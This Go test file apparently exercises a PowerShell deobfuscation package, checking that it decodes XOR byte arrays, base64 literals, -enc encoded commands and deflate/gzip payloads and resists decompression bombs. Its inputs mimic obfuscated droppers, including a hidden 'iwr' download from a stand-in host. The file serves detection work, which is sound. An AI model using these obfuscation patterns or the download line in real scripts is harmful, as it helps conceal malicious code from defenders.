package unmask

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"encoding/base64"
	"runtime"
	"strings"
	"testing"
)

func TestByteArrayDeclines(t *testing.T) {
	const list = "(107,117,109,110,111,112,113)"
	for _, src := range []string{
		`iex 'cls'; $k=gk; $b=` + list + `|%{[char]($_ -bxor $k)}`,
		`$b=` + list + `|%{[char]($_ -bxor $k)}`,
		`$b=` + list + `|%{[char]($k -bxor $_)}`,
		`$x = $y -bxor 3; $b=` + list + `|%{[char]($_ -bxor $k)}`,
		`$ports=(80,81,82,83,84)`,
		`$ports=(80,81,82,83,84); foo ($ports -join $sep)`,
		`iex 'cls'; $ports=(80,81,82,83,84); foo ($ports -join $sep)`,
	} {
		for _, l := range Run(src, Options{}).Layers {
			if strings.HasPrefix(l.Technique, "byte-array") {
				t.Errorf("Run(%q) made up %q", src, l.Output)
			}
		}
	}
	for src, want := range map[string]string{
		`$b=` + list + `|%{[char]($_ -bxor 3)}; foo $z`:                  "hvnmlsr",
		`$b=` + list + `|%{[char]$_}; foo $z`:                            "kumnopq",
		`$b=` + list + `; foo ($b|%{$_ -as 'char'}) $z`:                  "kumnopq",
		`$b=` + list + `; foo ($b|%{[Convert]::ToChar([int]$_)}) $z`:     "kumnopq",
		`$b=` + list + `; foo ([Text.Encoding]::ASCII.GetString($b)) $z`: "kumnopq",
	} {
		if out, _, _ := byteArray(src); out != want {
			t.Errorf("byteArray(%q) = %q, want %q", src, out, want)
		}
	}
}

// TestPayloadBehindBlob: what decodes to no text does not hide what follows.
func TestPayloadBehindBlob(t *testing.T) {
	lit := func(b []byte) string {
		return "[Convert]::FromBase64String('" + base64.StdEncoding.EncodeToString(b) + "')"
	}
	binary := []byte("\x00\x01\xfe\xff\x90\x91\x92\x93\x00\x01\xfe\xff")
	const text = "iwr http://a.example.com/x"
	enc := encodedCommandScript(text)
	enc = enc[strings.LastIndexByte(enc, ' ')+1:]
	for _, src := range []string{
		"$k=" + lit(binary) + "; $z=" + lit([]byte(text)),
		"$k=" + lit([]byte("\x01\x00\x02\x00\x03\x00\x00\x00\x04\x00")) + "; $z=" + lit([]byte(text)), // no UTF-16 either
		"$j='FromBase64String(''=AAA'')'; $z=" + lit([]byte(text)),
		"$k=" + lit(binary) + "; $z=" + lit(deflated(t, []byte(text))) + " # IO.Compression.DeflateStream",
		"foo -e " + base64.StdEncoding.EncodeToString(binary) + "; bar -enc " + enc,
		"foo -e Something -enc " + enc,
	} {
		if r := Run(src, Options{}); last(r) != text {
			t.Errorf("Run(%q)\n%s", src, layersOf(r))
		}
	}
}

// TestManyBlobs: many payloads that fail, or what they inflate to, are not
// much work, which what is allocated for them tells.
func TestManyBlobs(t *testing.T) {
	bomb := base64.StdEncoding.EncodeToString(deflated(t, make([]byte, inflateLimit)))
	var zipped bytes.Buffer
	zw := gzip.NewWriter(&zipped)
	if _, err := zw.Write(make([]byte, inflateLimit)); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	gzipBomb := base64.StdEncoding.EncodeToString(zipped.Bytes())
	for _, unit := range []string{
		"FromBase64String('" + gzipBomb + "');Compression;",
		"FromBase64String('" + bomb + "');Compression;", "FromBase64String('AAEC');Compression;", "FromBase64String('AAEC');",
		"FromBase64String('=AAA');", " -e AAECAwQF", " -e =AAAAAAA",
	} {
		src := strings.Repeat(unit, 1<<20/len(unit))
		var before, after runtime.MemStats
		runtime.ReadMemStats(&before)
		base64Literal(src)
		encodedCommand(src)
		runtime.ReadMemStats(&after)
		if n := (after.TotalAlloc - before.TotalAlloc) >> 20; n > 256 {
			t.Errorf("%.40q: %d MB", unit, n)
		}
	}
}

func deflated(t *testing.T, b []byte) []byte {
	t.Helper()
	var out bytes.Buffer
	w, err := flate.NewWriter(&out, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	if _, err = w.Write(b); err != nil {
		t.Fatal(err)
	}
	if err = w.Close(); err != nil {
		t.Fatal(err)
	}
	return out.Bytes()
}
